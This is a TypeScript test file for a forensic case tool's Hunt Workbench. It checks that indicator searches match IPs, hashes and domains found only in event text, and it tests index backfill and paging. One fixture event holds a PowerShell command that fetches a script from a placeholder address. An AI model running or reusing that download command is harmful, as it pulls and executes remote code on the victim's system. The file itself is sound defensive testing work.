// #3456: a Hunt Workbench `ioc="<value>"` finds an event whose only mention of the indicator is in
// its description or message, in the forensic timeline and the super-timeline, through the case
// SQLite index (real stores, real worker) — and a case indexed before the change is backfilled once.
import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CaseStore } from "../../src/storage/caseStore.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { SuperTimelineStore } from "../../src/analysis/superTimelineStore.js";
import { SqliteHuntEventSource } from "../../src/analysis/huntQuerySource.js";
import { executeHuntQuery } from "../../src/analysis/huntQueryExecutor.js";
import { parseHuntQuery } from "../../src/analysis/huntQueryParser.js";
import { caseSqliteWorker } from "../../src/analysis/caseSqliteWorker.js";
import { loadDatabaseSync } from "../../src/analysis/sqliteRuntime.js";
import { emptyState, type ForensicEvent } from "../../src/analysis/stateTypes.js";
import type { HuntDataset } from "../../src/analysis/huntQueryTypes.js";

const CASE = "c1";
const SHA256 = "c".repeat(63) + "d";

function event(p: Partial<ForensicEvent> & { id: string }): ForensicEvent {
  return {
    timestamp: "2026-01-01T00:00:00Z",
    description: "",
    severity: "Medium",
    sources: ["test"],
    ...p,
  } as ForensicEvent;
}

const EVENTS: ForensicEvent[] = [
  event({ id: "ip-text", description: 'powershell -c "iwr http://198.51.100.23/a.ps1"' }),
  event({ id: "ip-near", description: "connection to 198.51.100.230 and 10.0.0.12" }),
  event({ id: "hash-text", description: `dropped file hash ${SHA256.toUpperCase()}` }),
  event({ id: "domain-msg", description: "DNS query", message: "query for beacon.example.com A" }),
  event({ id: "structured", description: "net flow", srcIp: "203.0.113.5" }),
  event({ id: "both", description: "flow from 203.0.113.5 noted", srcIp: "203.0.113.5" }),
];

let root: string;
let stateStore: StateStore;
let superStore: SuperTimelineStore;
let source: SqliteHuntEventSource;

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "dfir-3456-"));
  const cases = new CaseStore(root);
  await cases.createCase({ caseId: CASE, name: "n", investigator: "i", aiProvider: null });
  stateStore = new StateStore(cases);
  superStore = new SuperTimelineStore(cases);
  source = new SqliteHuntEventSource(stateStore, superStore);
  await stateStore.save({ ...emptyState(CASE), forensicTimeline: EVENTS });
  await superStore.append(
    CASE,
    EVENTS.map((e) => ({ ...e, id: `s-${e.id}` })),
  );
});

afterEach(async () => {
  vi.restoreAllMocks();
  await rm(root, { recursive: true, force: true });
});

async function hunt(dataset: HuntDataset, query: string): Promise<string[]> {
  const result = await executeHuntQuery({ caseId: CASE, dataset, parsed: parseHuntQuery(query), source });
  return result.events.map((e) => e.id.replace(/^s-/, "")).sort();
}

function withDb<T>(fn: (db: InstanceType<ReturnType<typeof loadDatabaseSync>>) => T): T {
  const DatabaseSync = loadDatabaseSync();
  const db = new DatabaseSync(stateStore.databasePath(CASE));
  try {
    return fn(db);
  } finally {
    db.close();
  }
}

describe.each(["forensic", "super"] as const)("Hunt ioc= over text indicators (%s)", (dataset) => {
  it("finds an IP named only in the description, exactly", async () => {
    expect(await hunt(dataset, 'ioc="198.51.100.23"')).toEqual(["ip-text"]);
    expect(await hunt(dataset, 'ioc="10.0.0.1"')).toEqual([]);
  });

  it("finds a hash named in upper case by its lower-case value", async () => {
    expect(await hunt(dataset, `ioc="${SHA256}"`)).toEqual(["hash-text"]);
    expect(await hunt(dataset, `ioc="${SHA256.slice(0, 32)}"`)).toEqual([]);
  });

  it("finds a domain named only in the message, but not its parent", async () => {
    expect(await hunt(dataset, 'ioc="beacon.example.com"')).toEqual(["domain-msg"]);
    expect(await hunt(dataset, 'ioc="example.com"')).toEqual([]);
  });

  it("returns a row once when the value is both structured and in the text", async () => {
    expect(await hunt(dataset, 'ioc="203.0.113.5"')).toEqual(["both", "structured"]);
  });

  it("keeps structured predicates structured", async () => {
    expect(await hunt(dataset, 'source.ip="198.51.100.23"')).toEqual([]);
  });
});

describe("a case indexed before #3456", () => {
  it("backfills the text index once, then stays read-only", async () => {
    withDb((db) => {
      db.exec("DELETE FROM entity_values WHERE name='iocText'");
      db.exec("DELETE FROM storage_meta WHERE key='event_ioc_text_version'");
    });
    const ops: string[] = [];
    const original = caseSqliteWorker.request.bind(caseSqliteWorker);
    vi.spyOn(caseSqliteWorker, "request").mockImplementation((message) => {
      ops.push(String((message as { op?: unknown }).op));
      return original(message);
    });

    expect(await hunt("super", 'ioc="198.51.100.23"')).toEqual(["ip-text"]);
    expect(await hunt("forensic", 'ioc="198.51.100.23"')).toEqual(["ip-text"]);
    expect(ops.filter((op) => op === "ensureEventIocText")).toHaveLength(1);

    ops.length = 0;
    expect(await hunt("forensic", 'ioc="beacon.example.com"')).toEqual(["domain-msg"]);
    expect(ops).not.toContain("ensureEventIocText");
  });

  it("a direct store read on a stale case builds the index and answers", async () => {
    withDb((db) => {
      db.exec("DELETE FROM entity_values WHERE name='iocText'");
      db.exec("DELETE FROM storage_meta WHERE key='event_ioc_text_version'");
    });
    const page = await stateStore.queryForensicTimeline(CASE, {
      ioc: "198.51.100.23",
      iocIncludesText: true,
    });
    expect(page.entities.map((e) => e.id)).toEqual(["ip-text"]);
  });

  it("an edit that removes the mention drops the row from ioc=", async () => {
    const state = await stateStore.load(CASE);
    await stateStore.save({
      ...state,
      forensicTimeline: state.forensicTimeline.map((e) =>
        e.id === "ip-text" ? { ...e, description: "powershell -c redacted" } : e,
      ),
    });
    expect(await hunt("forensic", 'ioc="198.51.100.23"')).toEqual([]);
  });
});

describe("Hunt ioc= paging over both index halves", () => {
  it("pages through structured and text matches in timeline order without repeats", async () => {
    const many = Array.from({ length: 7 }, (_, i) =>
      i % 2 === 0
        ? event({ id: `p${i}`, description: "flow", dstIp: "198.51.100.77" })
        : event({ id: `p${i}`, description: "callback to 198.51.100.77" }),
    );
    await stateStore.save({ ...emptyState(CASE), forensicTimeline: many });
    const parsed = parseHuntQuery('ioc="198.51.100.77"');
    const seen: string[] = [];
    let cursor: string | undefined;
    do {
      const page = await executeHuntQuery({
        caseId: CASE,
        dataset: "forensic",
        parsed,
        source,
        limit: 2,
        cursor,
        limits: { scanPageSize: 2 },
      });
      seen.push(...page.events.map((e) => e.id));
      cursor = page.nextCursor ?? undefined;
    } while (cursor);
    expect(seen).toEqual(many.map((e) => e.id));
  });
});
